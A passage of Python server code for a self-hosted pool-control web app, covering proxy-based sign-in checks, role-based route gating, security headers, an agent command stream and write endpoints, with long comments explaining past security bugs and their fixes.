        person, which it does only for a request that passed the proxy check.
        A request the proxy did not vouch for has its role header ignored the
        same way its identity header is -- the vhost strips both from every
        client, and a sibling container fails the secret.
        """
        if not self.signed_in():
            return ()
        return access.parse_roles(self.headers.get_all(GROUPS_HEADER) or ())

    def may(self, route, cfg):
        """access.may() for whoever this request is, with its roles."""
        return access.may(self.whoami(), route, cfg, self.roles())

    def signed_in(self):
        """Did a proxy vouch for a person?

        whoami() has TWO not-a-person answers -- "local" (loopback, no proxy)
        and "anonymous" (off-box, proxy sent no identity). Five call sites tested
        `!= "local"` and meant "signed in", so adding the second sentinel made
        every anonymous visitor look signed in: / redirected them to
        /admin.html, which Caddy gates, and the public site became unreachable.
        One predicate, so the two sentinels cannot drift apart again.
        """
        return self.whoami() not in ("local", "anonymous")

    def whoami(self):
        """Who the proxy says this is. 'local' when there is no proxy, which is
        the loopback case where being on the machine is the authentication."""
        # IS THIS REQUEST ACTUALLY FROM THE PROXY? Asked before any identity
        # header is read, because until it is answered they are just strings a
        # client chose. See PROXY_SECRET.
        if PROXY_SECRET and not same_secret(
                (self.headers.get(PROXY_AUTH_HEADER) or "").strip(), PROXY_SECRET):
            # Fall through to the peer test rather than returning here: a
            # loopback caller -- a shell inside the container -- is still
            # 'local' with the secret set.
            return self._peer_identity()
        for h in IDENTITY_HEADERS:
            # .strip() BEFORE the truthiness test. A header whose value is only
            # whitespace — 0x0B and 0x0C reach here intact — used to return "",
            # which is neither an identity nor the "local" sentinel, and every
            # caller downstream had to guess which it meant.
            v = (self.headers.get(h) or "").strip()[:120]
            if v:
                return v
        # NO HEADER IS NOT THE SAME AS NO PROXY.
        #
        # "local" means "being on this machine IS the authentication", and
        # access.role() grants it admin unconditionally on that basis. True of a
        # shell inside the container; NOT true of a request that arrived from
        # somewhere else carrying no identity, which is what a misconfigured
        # proxy produces -- oauth2-proxy without --set-xauthrequest=true
        # forwards the request with no X-Auth-Request-* header at all, and every
        # such caller was landing on the admin sentinel.
        #
        # PUBLIC_HOST already refuses those at the write gate, so this was not
        # reachable on the deployed host. But it was one environment variable
        # away from reachable, and seeing that it was safe required reading two
        # distant facts together -- which is the reasoning this avoids by
        # answering differently.
        return self._peer_identity()

    def _peer_identity(self):
        """'local' for a loopback caller, 'anonymous' for anyone else."""
        peer = (self.client_address or ("",))[0]
        if peer in ("127.0.0.1", "::1", "::ffff:127.0.0.1", ""):
            return "local"
        return "anonymous"

    def send_response(self, code, message=None):
        # Per response, not per connection: a keep-alive connection carries
        # several, and what one decided about caching must not leak into the
        # next. send_error() comes through here too.
        self._status, self._cache_sent = code, False
        super().send_response(code, message)

    def send_header(self, keyword, value):
        if keyword.lower() == HDR.CACHE_HEADER.lower():
            self._cache_sent = True
        super().send_header(keyword, value)

    def end_headers(self):
        # CACHING IS DECIDED BY headers.cache_control(), and only for a
        # successful response. Every page used to be no-store, which was right
        # while each write re-rendered inside its request; the pages now carry
        # an ETag and are revalidated on every use (no-cache), admin.html is
        # never stored by a shared cache (private), and the landing images are
        # kept for a day. A 404, a 401 or a redirect stays no-store whatever
        # its path, so a missing image is not remembered as missing for a day.
        # A route that chose its own -- the JSON and download paths, the
        # redirect -- is left with what it chose.
        if not self.path.startswith("/api/") and not getattr(self, "_cache_sent", False):
            ok = getattr(self, "_status", 200) in (200, 304)
            self.send_header(HDR.CACHE_HEADER,
                             HDR.cache_control(self.decided_path()) if ok else HDR.NO_STORE)
        etag = getattr(self, "_etag", None)
        if etag and getattr(self, "_status", 200) in (200, 304):
            self.send_header(HDR.ETAG_HEADER, etag)
        self._etag = None
        # Deliberately no Access-Control-Allow-Origin: withholding it is what
        # stops a cross-origin page from reading the token out of /api/health.
        #
        # headers.py is the one statement of this set, NAMES INCLUDED, because
        # it used to be two that disagreed: this block sent four and the Caddy
        # vhost sent four, and the two fours were different ones.
        #
        # THE POLICY IS TAKEN FROM THE PAGE BEING SERVED, not written here.
        # The page loads nothing from anywhere and carries exactly one inline
        # script, so the policy names that script by digest rather than
        # allowing inline script wholesale — which is the one directive that
        # could not help with the XSS this project actually shipped.
        #
        # Derived per response rather than at render, because a render can
        # happen in a different process from the one serving; see headers.py.
        for name, value in HDR.for_response(self._csp()):
            self.send_header(name, value)
        super().end_headers()

    def _csp(self):
        """The policy for this response: the page's own, or the baseline.

        Anything that is not one of our HTML pages — JSON, a CSV export, a 404,
        a 421 — gets `script-src 'none'`, because nothing in those executes and
        a response that does not need a permission does not get one.
        """
        path = self.path.split("?")[0].split("#")[0]
        if not path.endswith(".html") and not path.endswith("/"):
            return HDR.BASELINE_CSP
        try:
            target = self.translate_path(self.path)
            # `/` IS A PAGE. translate_path answers the directory, and
            # SimpleHTTPRequestHandler then serves index.html out of it — so
            # asking the directory for a policy returns the baseline, which
            # refuses the landing page's own script. The public build is the
            # one served at `/`, which is to say the one every anonymous
            # visitor gets, so this is the case that must not be the one that
            # was overlooked.
            if os.path.isdir(target):
                target = os.path.join(target, "index.html")
            return HDR.csp_for_file(target)
        except Exception:
            # A policy is not worth a 500. The baseline refuses the page's own
            # script, which is a visible failure on a page nobody can use
            # anyway if this raised.
            return HDR.BASELINE_CSP

    def do_GET(self):
        if not self.host_ok():
            return self._json(421, {"error": "unrecognised Host"})
        if self.path.split("?")[0] == "/api/agent/commands":
            return self.stream_commands()
        if self.path.split("?")[0] == "/api/agent/pod":
            # Its own read-only token, never the agent's: see vault.POD_READ_SECRET.
            if not self.pod_read_ok():
                return self._json(401, {"error": "a valid pod read token is required"})
            got = pod_status()
            if got is None:
                return self._json(404, {"error": "no WaterGuru pull has been saved yet"})
            return self._json(200, got)
        # The authenticated page is never served without an identity, whatever
        # the proxy did with the path — including how it spelled it.
        #
        # CASE IS A SPELLING. This compared the path to two lowercase literals,
        # so /ADMIN.HTML matched neither and went straight to the file handler.
        # What was left holding the private build shut was the CASE SENSITIVITY
        # OF THE FILESYSTEM — ext4 in the container 404s it, APFS on a
        # workstation serves it — which is a mount option, not a boundary. The
        # compose file calls /site "a cache of what is in /data", one plausible
        # edit away from sitting on the CIFS share, which is case-insensitive.
        #
        # Entra held, because Caddy's `path` matcher lowercases before it
        # compares and so is case-insensitive where this was not. That is the
        # point: the two layers disagreed about which requests they were about,
        # and this one is the layer whose whole purpose is the day the proxy
        # rule stops matching. Refusing the uppercase spelling costs nothing
        # where the filesystem would have 404'd it — an anonymous caller gets
        # 401 rather than 404 for a file that is not there.
        if PUBLIC_HOST and self.decided_path().rstrip("/").lower() in ("/admin.html", "/admin"):
            if not self.signed_in():
                return self._json(401, {"error": "sign-in required"})
        # A SIGNED-IN VISITOR LANDING ON "/" GOT THE PUBLIC PAGE.
        #
        # The gate is on /admin.html, so the bare domain always served the
        # public build — which means anybody who signed in, then came back to
        # the site later, silently lost the refresh control, Pool control,
        # Chemicals and Settings, with nothing on the page explaining why. It
        # reads as features disappearing rather than as a different build.
        #
        # /index.html still serves the public page unconditionally, so the
        # public view remains reachable deliberately rather than only by
        # signing out.
        if (PUBLIC_HOST and self.decided_path().rstrip("/") in ("", "/")
                and self.signed_in()):
            self.send_response(302)
            self.send_header("Location", "/admin.html")
            self.send_header(HDR.CACHE_HEADER, HDR.NO_STORE)
            self.end_headers()
            return

        route = self.decided_path()
        if route == "/api/export" or route.startswith("/api/export/"):
            # Somebody's whole pool history. Same gate as the authenticated
            # page: a signed-in person only, and never an anonymous caller on a
            # public host. The Caddy @private list carries these paths too, so
            # this is the second of two locks rather than the only one.
            if PUBLIC_HOST and not self.signed_in():
                return self._json(401, {"error": "sign-in required"})
            # AND the role. access.NEEDS says this route is admin, and it said so
            # while nothing consulted it: the authorization check lives in
            # do_POST and the export is a GET, so a `view` account could download
            # every reading, every dose, every settings change and audit.csv
            # itself — the record of who did what. A table that declares a
            # permission nothing enforces is worse than no table, because the
            # next person reads it and believes it.
            ok, need, have = self.may("/api/export", config.load())
            if not ok:
                return self._json(403, {"error": f"this needs {need} access and "
                                                 f"you have {have}",
                                        "need": need, "have": have})
            if route == "/api/export":
                blob = export_zip(config.load())
                stamp = dt.datetime.now().strftime("%Y%m%d")
                return self._download(blob, f"poolhound-{stamp}.zip",
                                      "application/zip")
            name = route[len("/api/export/"):]
            blob = export_one(name, config.load())
            if blob is None:
                return self._json(404, {"error": "no such export"})
            return self._download(blob, name, "text/csv; charset=utf-8")

        if self.path.split("?")[0] == "/api/health":
            if not self.origin_ok():
                return self._json(403, {"error": "cross-origin request refused"})
            from . import __version__ as ver
            who = self.whoami()
            # The session token is what unlocks writing, so a public visitor
            # does not get one. The page then renders read-only by itself
            # rather than offering buttons that would be refused.
            # signed_in IS SENT, so the page does not have to re-derive it.
            # This was the SIXTH call site of the sentinel bug and the only one
            # outside Python: the page tested `j.user !== 'local'`, which is
            # true of "anonymous", so every anonymous visitor to the public site
            # had their name rendered as the literal "anonymous" and was shown a
            # SIGN-OUT control -- the exact thing the comment beside that line
            # warns against, "a sign-out shown to somebody who is not signed in
            # is a dead control that makes the page look broken".
            #
            # The fix for the other five was one predicate; shipping its ANSWER
            # rather than its inputs is the same fix, applied across the wire.
            # A seventh sentinel would now change nothing on the page.
            # SAYS WHETHER THE TRUST BOUNDARY IS PROVEN, rather than leaving
            # it to be inferred. False means identity is being accepted on
            # docker network position alone -- see PROXY_SECRET. It is a
            # boolean about configuration, never the secret itself.
            # THE VERSION, THE START TIME AND proxy_auth ARE NOT FOR STRANGERS.
            # They went to every anonymous caller: the exact build to match
            # against an advisory, when the process last restarted, and whether
            # identity is currently believed on network position alone -- which
            # is a description of the weakness, handed to whoever asks. The
            # public page reads none of them. Moved into the private half below.
            body = {"ok": True, "api": 1,
                    "user": who, "public": bool(PUBLIC_HOST),
                    "signed_in": self.signed_in()}
            # THE SAME SENTINEL BUG AS THE REDIRECT, in the one response that
            # hands out the CSRF token. `who != "local"` meant "a person signed
            # in", and the moment whoami() gained a second not-a-person answer
            # every anonymous visitor to the public site was issued a session
            # token AND the private half of this body -- role, whether an agent
            # is connected, what is pending, and the panel's current equipment
            # states, which is operational detail about somebody's home.
            #
            # signed_in() covers both sentinels. Writes were still refused at the
            # proxy throughout, but the token is what makes the Origin/Host pair
            # meaningful and it is not something to hand to anybody who asks.
            if not PUBLIC_HOST or self.signed_in():
                body["token"] = TOKEN
                body.update({"version": ver, "started": STARTED,
                             "proxy_auth": bool(PROXY_SECRET)})
                # Answered by the process that actually holds the SSE
                # connections, which is the only one that knows. Withheld from
                # anonymous callers: whether the house is currently reachable is
                # operational detail about somebody's home, not a public stat.
                # So the page can dim what this reader cannot use. The refusal
                # above is the boundary; this is courtesy, and the page is one
                # file for everybody so it has to be asked for at runtime.
                _cfg = config.load()
                # The roles the identity provider presented, read the same
                # way every gate reads them, and RECORDED here -- every open
                # page polls this route -- so a schedule firing with nobody
                # present is judged by what the directory last said
                # (access.remembered). Only for a person: the console and
                # anonymous hold no roles to remember.
                _roles = self.roles()
                if self.signed_in():
                    access.remember(who, _roles, _cfg)
                body["role"] = access.role(who, _cfg, _roles)
                body["roles"] = [r for r in _roles
                                 if r.strip().lower() in access.role_map(_cfg)]
                body["access_policy"] = access.configured(_cfg)
                body["agents"] = QUEUE.agents_connected
                body["agent_revision"] = getattr(QUEUE, "agent_revision", None)
                # Why the agent routes are closed, when they are closed for a
                # reason other than nobody having configured a token. Read from
                # the last attempt rather than by asking the credential store
                # again: a failing Key Vault lookup is not cached, and this
                # endpoint is polled every few seconds.
                body["agent_token_error"] = _agent_token_error[0]
                # WHETHER A ROTATION IS HALF DONE. The step people do not take
                # is the last one — retiring the outgoing token — and until
                # somebody takes it this install is accepting two credentials.
                # Both halves are reported because they are different facts: a
                # second slot exists at all, and the Pi is still presenting it.
                # Never the token or its fingerprint; a deadline and a boolean.
                _prev = vault.agent_token_previous()
                body["agent_token_rotating"] = (
                    _prev[1].isoformat() if _prev else None)
                body["agent_on_previous_token"] = bool(_on_previous_token[0])
                # What has been asked for but not yet seen in a reading...
                body["pending"] = pending_devices()
                # ...and what the panel currently says, so the page can correct
                # itself without a full reload. Relying on location.reload() to
                # deliver the confirmed state made the whole mechanism depend on
                # a page load landing and being fresh — and a browser holding
                # the pre-command render would show "waiting" indefinitely with
                # nothing wrong on the server at all.
                body["states"] = current_states()
                # Whether the thread that fires schedules and auto-offs is
                # alive, answered by the process that owns it. Nothing inside
                # a process can report the process's absence -- bin/watch
                # reads the file's alive_at for that -- but a thread that died
                # inside a live server is exactly what this can see.
                from . import schedule as _sched
                body["scheduler"] = _sched.health()
                # Whether the pages are current, and the last render that
                # failed. Renders happen on a thread now, after the request
                # that caused them has answered, so this is where a failure
                # that nobody was waiting for is said.
                from . import renderer as _renderer
                body["render"] = _renderer.status()
            return self._json(200, body)
        if self.path.split("?")[0] == "/api/rows":
            # Gated like the export it slices: this is the household's own
            # history, and the whole point is that it reaches further back than
            # the page does.
            if PUBLIC_HOST and not self.signed_in():
                return self._json(401, {"error": "sign-in required"})
            _cfg = config.load()
            ok, need, have = self.may("/api/rows", _cfg)
            if not ok:
                return self._json(403, {
                    "error": f"this needs {need} access and you have {have}",
                    "needs": need, "have": have})
            q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            name = (q.get("file") or [""])[0]
            # The file's own price, on top of the route's. Without this a view
            # account reached audit.csv here that /api/export refuses them.
            need_file = FILE_NEEDS.get(name, "admin")
            if name in EXPORTABLE and not access.allows(have, need_file):
                return self._json(403, {
                    "error": f"{name} needs {need_file} access and you have {have}",
                    "needs": need_file, "have": have})
            # A PARAMETER THE RESPONSE REPORTS BACK IS ONE THE ROUTE ACCEPTS.
            #
            # `limit` was never read from the query and the response echoed
            # "limit": 500 as though it were the caller's, so ?limit=1 returned
            # 387 rows and said 500. And an unparseable date answered
            # {"matched": 0} — an authoritative "there are no rows" for a
            # question the route never understood, which is worse than an
            # error because the caller believes it.
            since = (q.get("since") or [""])[0][:32]
            until = (q.get("until") or [""])[0][:32]
            for label, v in (("since", since), ("until", until)):
                if v and not re.fullmatch(r"\d{4}-\d{2}(-\d{2}([T ].*)?)?", v):
                    return self._json(400, {
                        "error": f"{label}={v!r} is not a date. Use YYYY-MM-DD, "
                                 f"or a full timestamp."})
            raw_limit = (q.get("limit") or [""])[0]
            limit = ROWS_MAX
            if raw_limit:
                try:
                    limit = int(raw_limit)
                except ValueError:
                    return self._json(400, {
                        "error": f"limit={raw_limit!r} is not a whole number."})
                if limit < 1:
                    return self._json(400, {"error": "limit has to be at least 1."})
                limit = min(limit, ROWS_MAX)
            got = rows_slice(name, _cfg, since=since, until=until, limit=limit)
            if got is None:
                return self._json(404, {"error": f"no readable file named {name!r}",
                                        "available": sorted(n for n in EXPORTABLE
                                                            if n.endswith(".csv"))})
            return self._json(200, got)
        if self.path.split("?", 1)[0] == "/api/schedules":
            # LIVE, so fetched: a render happens in a different process and
            # its idea of "next due" is stale the moment it is written.
            if PUBLIC_HOST and not self.signed_in():
                return self._json(401, {"error": "sign-in required"})
            _cfg = config.load()
            ok, need, have = self.may("/api/schedules", _cfg)
            if not ok:
                return self._json(403, {
                    "error": f"this needs {need} access and you have {have}",
                    "needs": need, "have": have})
            from . import schedule as _sched
            return self._json(200, _sched.listing(_cfg))
        if self.path.split("?", 1)[0] == "/api/notify-pause":
            # Whether email is paused, and until when. Fetched, because a
            # pause ends on its own and the page was rendered before it did.
            if PUBLIC_HOST and not self.signed_in():
                return self._json(401, {"error": "sign-in required"})
            _cfg = config.load()
            ok, need, have = self.may("/api/notify-pause", _cfg)
            if not ok:
                return self._json(403, {
                    "error": f"this needs {need} access and you have {have}",
                    "needs": need, "have": have})
            return self._json(200, pause_status(_cfg))
        if self.path.split("?", 1)[0] == "/api/scenes":
            # The household's scenes, for the Control tab and the schedule
            # form. Fetched, for the reason everything live is.
            if PUBLIC_HOST and not self.signed_in():
                return self._json(401, {"error": "sign-in required"})
            _cfg = config.load()
            ok, need, have = self.may("/api/scenes", _cfg)
            if not ok:
                return self._json(403, {
                    "error": f"this needs {need} access and you have {have}",
                    "needs": need, "have": have})
            from . import scenes as _SC, schedule as _S
            # The panel's newest reading says which scenes are on. A small
            # tail: only the last row is read, and this is the CIFS share.
            return self._json(200, _SC.listing(_cfg, _S.recent_samples(tail=16 * 1024)))
        if self.path.split("?", 1)[0] == "/api/panel-schedules":
            # The panel's own programs and AqualinkD's cron schedules, as the
            # Pi last pushed them. Fetched for the same reason as the route
            # above; NOT /api/schedules, which is this server's own scheduler.
            if PUBLIC_HOST and not self.signed_in():
                return self._json(401, {"error": "sign-in required"})
            _cfg = config.load()
            ok, need, have = self.may("/api/panel-schedules", _cfg)
            if not ok:
                return self._json(403, {
                    "error": f"this needs {need} access and you have {have}",
                    "needs": need, "have": have})
            from . import programs as _prog
            return self._json(200, _prog.listing(_cfg))
        if self.path.split("?", 1)[0] == "/api/commands":
            # The control tab's history was BAKED INTO THE RENDER. Cron renders
            # every six hours through `docker compose exec`, which is a
            # different process with an empty queue -- so twice a day the page
            # erased the command history and asserted "Nothing issued yet this
            # session. ... it starts empty after a restart", a restart that had
            # not happened, while the serving process still held the commands.
            # That is the defect README records as fixed for the offline banner
            # and left unfixed for the table beside it.
            #
            # Two halves, because they answer different questions. `session` is
            # this process's ring: what was issued and what the agent said back.
            # `durable` is audit.csv on the share, which survives a restart --
            # and which the page has been pointing readers at while giving them
            # no way to read it. audit.load() had zero callers.
            # The same door /api/export uses: behind a proxy, an identity the
            # proxy vouched for. "local" reaching a PUBLIC_HOST process means no
            # proxy header arrived, which is an anonymous caller, not the owner
            # at the console.
            if PUBLIC_HOST and not self.signed_in():
                return self._json(401, {"error": "sign-in required"})
            _cfg = config.load()
            ok, need, have = self.may("/api/commands", _cfg)
            if not ok:
                return self._json(403, {
                    "error": f"this needs {need} access and you have {have}",
                    "needs": need, "have": have})
            try:
                # dict(r): audit.load() hands out shared, read-only rows, and
                # this list is annotated below.
                durable = [dict(r) for r in audit.load(_cfg, limit=200)
                           if (r.get("action") or "").startswith("control")]
                # The same sentence the session half renders, rebuilt from what
                # the row kept, so the table reads identically before and after
                # a restart. Without it the durable half showed the DEVICE in
                # the command column and the value asked for in the result
                # column, which is not what either column is for.
                for r in durable:
                    if r.get("action") == "control" and not r.get("what"):
                        # CMD.from_detail, not a split here. This built the
                        # value as a STRING, and describe() asks whether it is
                        # truthy -- so "0" was true and every switch-OFF in
                        # this half of the table rendered as ON, which is the
                        # half that survives a restart.
                        r["what"] = CMD.describe(
                            CMD.from_detail(r.get("object", ""),
                                            r.get("detail") or ""), _cfg)
            except Exception:
                durable = []
            # AND WHAT WAS SWITCHED WITHOUT US, which is most of it. Derived
            # from the samples rather than from any log, because the panel
            # keeps none — see switchlog.py. Served here rather than rendered
            # for the same reason the two halves above are: a render can happen
            # in a different process from the one serving, and this table has
            # already been erased twice a day once.
            #
            # The whole audit is passed, not `durable`: that list is filtered to
            # 200 rows and sliced to 50 for display, and an attribution that
            # depended on a display limit would credit a person's command to the
            # panel as soon as the table got long enough.
            try:
                # Through the loader cache, like every other reader: this
                # parsed the whole of samples.csv on every request.
                from . import render as _render
                _samples = _render.rows("samples.csv", data=config.data_dir(_cfg))
                # SUMMARISED OVER THE WHOLE RECORD, PAGINATED AFTERWARDS.
                # Built from the sliced list, the sentence read "120 change(s)
                # in the record" when the record held 272 -- the limit reported
                # as the total, which is the truncation that says nothing about
                # itself.
                _audit = audit.load(_cfg, limit=10 ** 6)
                # THE FILTERS ARE APPLIED TO THE WHOLE OF IT, in one place, by
                # a pure function the suite can give a record to. Filtering in
                # the page would have searched whatever slice the page happened
                # to hold and reported a count for the rest.
                q = urllib.parse.parse_qs(
                    urllib.parse.urlparse(self.path).query)
                # The switching derived from the samples is remembered
                # against the identities of the three files it comes from, so
                # a request with nothing new behind it does not walk a year of
                # samples again. The session half is this process's memory and
                # is merged fresh every time.
                from . import csvcache as _cc
                _dd = config.data_dir(_cfg)
                _key = (_cc.identity(os.path.join(_dd, "samples.csv")),
                        _cc.identity(audit.path(_cfg)),
                        _cc.identity(_cfg.get("_source") or ""))
                act = switchlog.activity(
                    _samples, _audit, QUEUE.history(200), _cfg, events_key=_key,
                    device=(q.get("device") or [""])[0],
                    how=(q.get("how") or [""])[0],
                    days=(q.get("days") or [""])[0] or None,
                    page=(q.get("page") or ["1"])[0],
                )
            except Exception:
                act = {"rows": [], "matched": 0, "total": 0, "page": 1,
                       "pages": 1, "per": switchlog.PER_PAGE, "note": "",
                       "from": 0, "to": 0}
            return self._json(200, {"session": QUEUE.history(20),
                                    "held": len(QUEUE.history(10 ** 9)),
                                    "durable": durable[:50],
                                    "durable_total": len(durable),
                                    "activity": act})
        if self.path.startswith("/api/"):
            return self._json(404, {"error": "no such endpoint"})
        return self._serve_static()

    def stream_commands(self):
        """Hold the connection open and write commands as they are issued.

        The heartbeat is not decoration. It keeps the NAT mapping alive on the
        house side and gives the agent something to time out against, so a link
        that has silently died is noticed in about 40 seconds rather than
        whenever the next command happens to be sent — which could be days.
        Two heartbeats, not one: see HEARTBEAT_S above for why, and for the
        measurement.
        """
        if self._head_only:
            # A HEAD on an endpoint whose whole answer is an open stream has
            # nothing to say, and starting one for a request that will read no
            # body leaves a subscriber nobody drains.
            return self._json(405, {"error": "not allowed"})
        # agent_ok() RETURNS A PAIR, and a pair is always true. This line read
        # `if not self.agent_ok():` from the day agent_ok() changed to say why
        # it refused (2026-09-16) until 2026-10-11, so the command stream took
        # anybody -- measured live, no token and a wrong one both answered 200
        # ": connected". Whoever connected was sent every command, who issued
        # it included, and counted as a connected agent, so the page could say
        # "sent" with the real agent gone. The POST routes had been updated and
        # this one had not. checks_gates.t_agent_ok_is_never_read_as_a_boolean
        # now refuses the spelling.
        ok, unavailable = self.agent_ok()
        if not ok:
            if unavailable:
                return self._json(503, {"error": "the agent token could not be read"})
            return self._json(403, {"error": "agent authentication failed"})
        # What the Pi is running, so --check can compare it to what was shipped
        # instead of reading an mtime rsync copied from the source checkout.
        QUEUE.agent_revision = (self.headers.get("X-Poolhound-Revision")
                                or "unknown")[:60]
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header(HDR.CACHE_HEADER, HDR.NO_STORE)
        self.send_header("X-Accel-Buffering", "no")   # nginx must not buffer this
        self.send_header("Connection", "keep-alive")
        self.end_headers()

        q = QUEUE.subscribe()
        try:
            self.wfile.write(b": connected\n\n")
            self.wfile.flush()
            while True:
                try:
                    cmd = q.get(timeout=HEARTBEAT_S)
                    # Evicted at the subscriber cap. Close the stream so the
                    # agent reconnects: without this it held an open connection
                    # against a queue nobody would ever put a command into
                    # again, and reported itself healthy the whole time.
                    if cmd is QUEUE.CLOSED:
                        self.wfile.write(b": closing, evicted at the subscriber "
                                         b"cap; reconnect\n\n")
                        self.wfile.flush()
                        return
                    payload = json.dumps(cmd).encode()
                    self.wfile.write(b"data: " + payload + b"\n\n")
                except Exception as e:
                    if not isinstance(e, __import__("queue").Empty):
                        raise
                    self.wfile.write(b": hb\n\n")
                self.wfile.flush()
        except (BrokenPipeError, ConnectionResetError, OSError):
            pass                                   # the agent went away; normal
        finally:
            QUEUE.unsubscribe(q)

    def do_OPTIONS(self):
        # No CORS preflight is ever granted. A cross-origin caller that needs
        # one is, by definition, trying to do something this API does not offer.
        self._json(405, {"error": "not allowed"})

    def do_POST(self):
        route = self.path.split("?")[0]
        if not self.host_ok():
            return self._json(421, {"error": "unrecognised Host"})

        # Agent routes authenticate with a bearer token instead of the session
        # token and origin pair, because a daemon has no page to load one from.
        if route.startswith("/api/agent/"):
            ok, unavailable = self.agent_ok()
            if not ok:
                # 503, not 403, when this server could not find out what the
                # token is. The agent retries a 503 and an operator reading the
                # Pi's log is told to look at the server rather than at the
                # token they just copied; a 403 said "your credential is wrong"
                # about a credential that was never checked.
                if unavailable:
                    return self._json(503, {
                        "error": "this server cannot check agent credentials right "
                                 "now — its own credential store did not answer. "
                                 "The reason is in the server log.",
                        "retry": True})
                return self._json(403, {"error": "agent authentication failed"})
            n, bad = self.content_length(256_000)
            if bad:
                return self._json(bad[0], {"error": bad[1]})
            try:
                raw = self.read_body(n, 30)
                if raw is None:
                    raise ValueError("the body did not arrive")
                body = json.loads(raw or b"{}")
                # THE GUARD NAMED THE CASE IT COULD NOT CATCH. This wrapped
                # json.loads alone, so a body that PARSES but is not an object —
                # `[1,2]`, `"hello"`, `42` — sailed past it and raised
                # AttributeError on the next `.get`, and the caller got no HTTP
                # status at all. To the Pi's agent that is indistinguishable
                # from the link dropping, and each one wrote a traceback into
                # the server's log. The sibling check on the ordinary write path has
                # had this isinstance test all along.
                if not isinstance(body, dict):
                    raise ValueError("not an object")
            except Exception:
                return self._json(400, {"error": "expected a JSON object"})
            if route == "/api/agent/sample":
                # ingest_sample marks the pages dirty on a stored sample only;
                # renderer.py renders them. This used to render here as well,
                # so every stored sample rendered admin.html twice.
                r, e = ingest_sample(body, config.load())
            elif route == "/api/agent/note":
                r, e = record_panel_change(body, config.load())
            elif route == "/api/agent/sync":
                # Scenes and schedules, kept in step with the Pi, which runs
                # them. Only when something changed (docs/LOCAL-AND-SYNC.md).
                from . import sync as _sync
                r, e = _sync.exchange(body, config.load())
            elif route == "/api/agent/schedules":
                # Both kinds of equipment schedule as the Pi read them. A
                # snapshot, replaced whole each time, so it is a JSON file and
                # not a CSV: nothing here is history.
                from . import programs as _prog
                r, e = _prog.ingest(body, config.load())
            elif route == "/api/agent/ack":
                # AN ACK NAMES A COMMAND, OR IT IS NOT AN ACK.
                #
                # Nothing was validated: an absent id became "", a JSON null
                # became the literal string "None", and an id that was never
                # issued was accepted — each one writing a PERMANENT
                # control.ack row to audit.csv on the share, and each rendered
                # in the Pool control log as a command whose name is blank or
                # the word "None". The queue forgets on restart; audit.csv does
                # not.
                cmd_id = str(body.get("id") or "")[:64]
                if not re.fullmatch(r"[0-9a-fA-F-]{8,64}", cmd_id):
                    return self._json(400, {"error": "an ack needs the id of the "
                                                     "command it answers"})
                outcome = {k: v for k, v in body.items() if k != "id"}
                # An id this process never issued is not refused — the server may
                # have restarted since, and the agent is right to report what it
                # did — but it must not be written to the permanent record as a
                # command, because nothing can ever pair it with one.
                known = QUEUE.knows(cmd_id)
                QUEUE.ack(cmd_id, outcome)
                # THE OTHER HALF OF A CONTROL ROW. "control" is recorded when a
                # command is issued and the answer was kept only in this
                # process's ring, which a restart or a second process empties --
                # so the durable trail said the spa heater had been ASKED for
                # and never whether the panel did it. One row per command, not
                # per sample: /api/agent/sample fires every fifteen minutes and
                # auditing that would be 35,000 rows a year of "a reading
                # arrived", which is what samples.csv already is.
                if known:
                    audit.record("control.ack", cmd_id,
                                 ", ".join(f"{k}={v}" for k, v in sorted(outcome.items()))[:400]
                                 or "no result reported",
                                 by="agent", cfg=config.load(), id=cmd_id)
                r, e = {"ok": True}, None
            else:
                return self._json(404, {"error": "no such endpoint"})
            return self._json(400, {"error": e}) if e else self._json(200, r)
        if not self.origin_ok():
            return self._json(403, {"error": "cross-origin request refused"})

        # The calculator's two pure routes skip the session token and the
        # identity check, because a public visitor is issued neither. The Origin
        # check above still applies: it is not protecting state here — there is
        # none — but it keeps another site from silently using this box as a
        # free image-processing endpoint on its own pages.
        public_route = route in PUBLIC_POST
        if public_route:
            if not public_rate_ok(self.client_key()):
                return self._json(429, {"error": "the calculator is busy; try again in "
                                                 "a minute"})
        elif not self.token_ok():
            return self._json(403, {"error": BAD_TOKEN})

        # Every write, and every control, needs a person behind it once this is
        # reachable from outside. The proxy is supposed to guarantee that, and
        # this refuses anyway.
        #
        # Not redundancy for its own sake: the failure being defended against is
        # a proxy rule that stops matching — a path renamed, a location block
        # edited, an Easy Auth setting cleared during an unrelated change. That
        # failure is silent and it fails OPEN. Checking here means it fails
        # closed instead, and the cost is one header comparison.
        if PUBLIC_HOST and not public_route and not self.signed_in():
            return self._json(401, {"error": "this needs a signed-in user. If you are "
                                             "seeing this from outside, the "
                                             "authentication in front of poolhound is "
                                             "not passing an identity header."})
        # Authentication said WHO. This says WHAT THEY MAY DO, which nothing
        # asked before: every write route was open to anyone the proxy admitted,
        # so a guest on a shared sign-in had the heaters and the credential
        # store. An install with no policy is unchanged — see access.py — and a
        # route nobody has classified needs admin, so a new endpoint is shut
        # until somebody opens it rather than open until somebody remembers.
        if not public_route:
            ok, need, have = self.may(route, config.load())
            if not ok:
                return self._json(403, {
                    "error": f"this needs {need} access and you have {have}",
                    "need": need, "have": have})

        if not route.startswith("/api/"):
            return self._json(404, {"error": "no such endpoint"})
        # A photograph is megabytes; everything else is a form. One limit for
        # both would either reject photos or let a stray request allocate megabytes.
        if route == "/api/photo":
            n, bad = self.content_length(PHOTO_MAX_BYTES)
            if bad:
                return self._json(bad[0], {"error": f"image larger than {PHOTO_MAX_BYTES >> 20} MB"
                                           if bad[0] == 413 else bad[1]})
            # THE READ AND THE DECODE ARE BOUNDED SEPARATELY. See _UPLOADS.
            # First a place to read into -- a few at once, within a byte
            # budget, at a minimum rate -- and only once the body is whole,
            # the decode slot. A slow upload holds an upload,
            # never the tracer.
            if not _UPLOADS.acquire(blocking=False):
                return self._json(503, {
                    "error": "too many photos are uploading; try again in a moment",
                    "retry": True})
            if not reserve_upload(n):
                _UPLOADS.release()
                return self._json(503, {
                    "error": "too many photos are uploading; try again in a moment",
                    "retry": True})
            try:
                try:
                    try:
                        raw = self.read_body(n, PHOTO_READ_DEADLINE_S,
                                             min_rate=UPLOAD_MIN_RATE)
                    except OSError:
                        raw = None
                finally:
                    _UPLOADS.release()
                if raw is None:
                    return self._json(400, {"error": "could not read the upload"})
                # BOUNDED, because the rate limiter counts arrivals and not
                # work in flight: thirty merely-large photos decoding at once
                # is the same OOM the pixel ceiling closes for one. A queue of
